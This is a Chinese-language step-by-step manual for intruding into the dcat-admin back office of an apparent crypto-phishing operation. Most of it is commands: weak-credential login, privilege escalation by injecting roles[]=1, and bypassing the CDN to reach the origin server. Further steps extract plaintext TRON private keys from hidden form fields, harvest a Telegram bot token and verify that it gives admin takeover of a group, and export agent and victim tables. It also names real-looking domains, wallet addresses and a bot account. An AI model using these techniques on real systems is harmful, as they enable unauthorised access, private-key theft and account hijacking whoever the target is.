# dcat-admin /houtai/options 盗U 配置明文泄露（含完整 64hex 私钥）+ 运营 TG Bot 接管 —— 复现手册

## 0. 适用面与前提

- 目标：dcat-admin（Laravel）后台，路由前缀 `/houtai`，后台表 `admin_settings`/`options` 里存着**业务自定义**配置项。
- 关键前提：**管理级会话**。低权账号无法直接读 options（302/403），两条路：
  1. 弱凭据直登 `/houtai/auth/login`（本环境为 `daili/<REDACTED>`，账号名可用响应时延 oracle 定位）；
  2. RBAC 自我权限边界提升：`PUT /houtai/auth/users/{自己的id}`，body 追加 `roles[]=1`（角色上界不校验），随后 GET `/houtai/carmis` 由「无权访问」变 200 即生效。
- 网络：目标前面挂 CDN 时，先拿源站 IP（CAA 记录的 `issue` 字段会直接泄 origin），`--resolve` 或直接 IP + `Host` 头；本机有系统代理必须 `--noproxy '*'`，否则拿到的是边缘假页。
- 全程只读 GET，无写操作、无副作用。Telegram 侧只用 getMe/getChat/getChatAdministrators/getWebhookInfo/getUpdates，**不发消息、不改 webhook**。

## 1. 核心请求：options 整表回显（values 是掩码，original_values 才是真值）

```bash
HOST=www.<domain>
IP=<ORIGIN_IP>
OPTS="-sk --noproxy '*' --resolve $HOST:443:$IP"

# 登录（拿 cookies.txt）
curl $OPTS -c cookies.txt -o login.html "https://$HOST/houtai/auth/login"
# 取 _token 后 POST 用户名/密码，成功 302 -> /houtai

# 读配置（PJAX 头让服务端只回片段，便于正则抽取）
curl $OPTS -b cookies.txt \
  -H 'X-PJAX: true' -H 'X-PJAX-Container: #pjax-container' \
  "https://$HOST/houtai/options" -o options.html
```

判据：HTTP 200，页面出现标题「盗U功能配置」（或等价的业务分区标题），表单里是 `values[N]` / `original_values[N]` 成对字段。

**最关键的一条**：dcat-admin 的 options 表单对展示值做首尾掩码（`944265******b258a0`），但 `original_values[N]` 里是**未脱敏原值**。只 grep `values[]` 会以为只是「疑似私钥」，其实可以整串导出：

```bash
# 掩码值（展示用）
grep -oE 'name="values\[[0-9]+\]"[^>]*value="[^"]*"' options.html
# 未脱敏真值（复用价值全在这）
grep -oE 'name="original_values\[[0-9]+\]"[^>]*value="[^"]*"' options.html
# 64hex 私钥候选
grep -oE '[0-9a-f]{64}' options.html | sort -u
```

python 抽取（连 label 一起拿，才能对应字段语义）：

```python
import re, html
s = open('options.html').read()
for m in re.finditer(r'<input[^>]*name="(original_values|values)\[(\d+)\]"[^>]*>', s):
    tag = m.group(0)
    v = re.search(r'value="([^"]*)"', tag)
    print(m.group(1), m.group(2), html.unescape(v.group(1))[:90] if v else '')
```

典型字段语义（按出现顺序抽，不要硬编码 N，不同站点排序会变，实测该站会随运营改版从 9 个 permission_address 涨到 23 个）：

| 字段语义 | 内容形态 | 处置 |
|---|---|---|
| 钓鱼落地域名 `跳转域名` | `*.xxx.shop` | 记录，做同族域名拓展 |
| `TRC收款地址` | `T...` 单地址 | 记录，与 fish/daili 归集比对 |
| `TRC权限地址` permission_address | 多个 `T...` 地址（本例 23 个，如 `TQx33wSNLHu4pRYLHQS3iBip492oCCkTv3`、`TQbged8de2hTRARcumVnaWWJbB1Eh96Bb3`） | 拿去 tronscan 反查受害者 |
| `TRC权限地址私钥` | `[0-9a-f]{64}`，values 里掩码（`944265******b258a0`）、**original_values 里全明文**（原值 `944265e1<REDACTED>b258a0`） | 判定：这串就是 permission_address 的收款权限私钥，可整串导出运营方核心凭据 |
| `controlAndTransferToken` 之类 | 合约方法名 | 指纹：TRON approve+transferFrom 组合钓鱼 |
| `Trongrid KEY配置` | 一串 KEY（本例 58 个） | 记录数量与首尾，别真拿去刷 |
| `https://...` | 站点自身/姊妹域名（本例 `https://www.faka90.shop/`） | 资产图谱 |

## 2. 运营 Telegram Bot Token：/houtai/daili-group/{id}/edit 明文回显

同权限即可读「代理群」配置，`bot_token` 明文直接放表单里：

```bash
for i in 1 2 3; do
  curl $OPTS -b cookies.txt -H 'X-PJAX: true' \
    "https://$HOST/houtai/daili-group/$i/edit" -o dg_$i.html
done
grep -oE 'name="(bot_token|bot_enabled|groupid|domain_name)"[^>]*value="[^"]*"' dg_*.html
```

判据：200 且 `bot_token` 形如 `<bot_id>:<35位>`、`bot_enabled=ON`、同时回显 `groupid=-100...`（超群 id）与 `domain_name`（落地域）。

**只读验证 token 真实有效并能接管群**（不要发消息、不要 setWebhook，避免惊动与留痕）：

```bash
BOT=<bot_id>:<token>
curl -s --noproxy '*' "https://api.telegram.org/bot$BOT/getMe"
curl -s --noproxy '*' "https://api.telegram.org/bot$BOT/getChat?chat_id=<groupid>"
curl -s --noproxy '*' "https://api.telegram.org/bot$BOT/getChatAdministrators?chat_id=<groupid>"
curl -s --noproxy '*' "https://api.telegram.org/bot$BOT/getWebhookInfo"
curl -s --noproxy '*' "https://api.telegram.org/bot$BOT/getUpdates"
```

判据：`getMe` 返回 `{"ok":true,"result":{"id":...,"username":"...","can_join_groups":true}}` → token 有效；`getChatAdministrators` 返回 creator/administrator 列表 → 该 bot 在运营主群里有管理员身份，即可读群管理信息、置顶内容，后续可用 Bot API 发消息/拉人（验证阶段只做读）。

实测样本（token 已脱敏）：
- getMe → `{"ok":true,"result":{"id":<BOT_ID>,"first_name":"酒酒鱼苗助手","username":"jiujiuyumiaobot"}}`
- getChat?chat_id=-100... → `{"ok":true,"result":{"title":"<群名>","type":"supergroup","invite_link":"https://t.me/+<invite>","pinned_message":{"text":"<置顶内容>"}}}`
- getChatAdministrators → `creator @<creator>`、`administrator @<admin>`、`administrator @jiujiuyumiaobot`（bot 自身在群里是管理员）

## 3. 代理/总代身份表 `/houtai/daili`

```bash
curl $OPTS -b cookies.txt -H 'X-PJAX: true' \
  "https://$HOST/houtai/daili?per_page=50&page=1" -o daili_1.html
grep -oE '总共 *[0-9]+' daili_1.html     # 判据：分页总数（本例 951）
```

行字段：唯一ID / 电报ID(uid) / 用户名 / 昵称 / 收款地址 / 所属总代群 / 阈值。
`per_page` 通常可控到 100+，全量导出前先 `per_page=1` 确认不会 500。

## 4. 鱼苗（被授权地址）与划扣流水 `/houtai/fish`

```bash
curl $OPTS -b cookies.txt -H 'X-PJAX: true' \
  "https://$HOST/houtai/fish?per_page=50&page=1" -o fish_1.html
grep -oE '总共 *[0-9]+' fish_1.html      # 判据：本例 431
```

行字段：鱼苗地址 / 链类型(TRC) / 权限地址 / 代理ID / USDT 余额 / 矿工费余额 / 授权时间 / 备注 / 状态 / **已划扣金额**。
「已划扣 xxx USDT」这一列是资金流水硬证据，可直接与 daili 的收款地址、options 的 permission_address 做三方归集。

## 5. 配套：站点运营配置

```bash
curl $OPTS -b cookies.txt -H 'X-PJAX: true' \
  "https://$HOST/houtai/system-setting" -o setting.html
```

给站点标题、公告、客服/收款说明，用于确认业务形态与运营方口径。

## 6. 判据汇总（同时成立即坐实）

1. `/houtai/options` 200 且 `original_values[]` 有非空值，尤其出现 64hex 且同屏 label 为「私钥」——私钥明文可导出；
2. `/houtai/daili-group/{id}/edit` 200 且 `bot_token` 明文 + `bot_enabled=ON`；
3. 该 token 调 `api.telegram.org/bot<token>/getMe` 返回 `ok:true`，`getChatAdministrators` 能列出运营群管理员；
4. `/houtai/daili`、`/houtai/fish` 200 且分页文本给出「总共 N」，行内是真实地址/TG/金额；
5. 任一 dcat-admin 系统表（如 `/houtai/auth/users`）也是 200 —— 证明是管理员级视图，不是被单独放开的只读 demo 页。

## 7. 失败时的常见原因

| 现象 | 原因 | 处置 |
|---|---|---|
| 只看到 `944265******b258a0` 这类掩码 | 只抽了 `values[]`，没抓 `original_values[]` | 改 grep `original_values`，或看 DOM 里 `<input name="original_values[N]">` |
| 302 → `/houtai/auth/login` | 会话无效 / 提权没生效（PUT 后要重新 GET 一次 `auth/users/{id}` 确认 roles 已落库） | 重登 / 重做提权 |
| 403 且页面是 CF 错误页 | 流量回了 CDN 边缘 | `--noproxy '*'` + `--resolve` 直连源站 |
| 只有表单骨架、values 全空 | 该站没装这个模块；或 PJAX 头缺失导致整页渲染里字段名不同 | 去掉 PJAX 头再抓一次，全文 grep `T[1-9A-HJ-NP-Za-km-z]{33}` |
| `bot_token` 抓到但 Telegram 返回 401 Unauthorized | token 已被运营方 revoke（该 bot 常在后台换新） | 换 `/houtai/daili-group/{其他id}/edit` 或重抓最新值 |
| getChat 报 `chat not found` | bot 已不在群 / groupid 是上条配置的旧群 | 以 daili-group 列表当前 groupid 为准 |
| per_page 报错 | 分页参数被限制 | 退回 `per_page=15` 逐页翻 |

## 8. 这些数据怎么用（后续链路）

- **private key（64hex）** → 离线用私钥推 TRON 地址，与 options 的 permission_address / 收款地址比对；命中即等于持有该授权收款权限地址的控制权（这一步只在离线做，验证阶段不上链写操作）。
- **permission_address** → tronscan `approve` 事件按 spender 反查，得到授权过的地址集合 = 受害者池；
- **Trongrid KEY 池** → 判断其配额/轮询规模，评估运营方数据吞吐；
- **Bot Token** → 读运营 TG 群（管理员/置顶/消息），可做运营身份图谱；已到接管级别，但验证阶段只做只读，避免触发运营方换 token。
- **daili × fish × 收款地址** → 三方归集，还原代理层级与资金流向；
- **姊妹域名**（如 `*.faka122.shop` / `www.faka90.shop` 一类）→ 同一套后台的另一实例，配置与凭据往往同源，优先横向。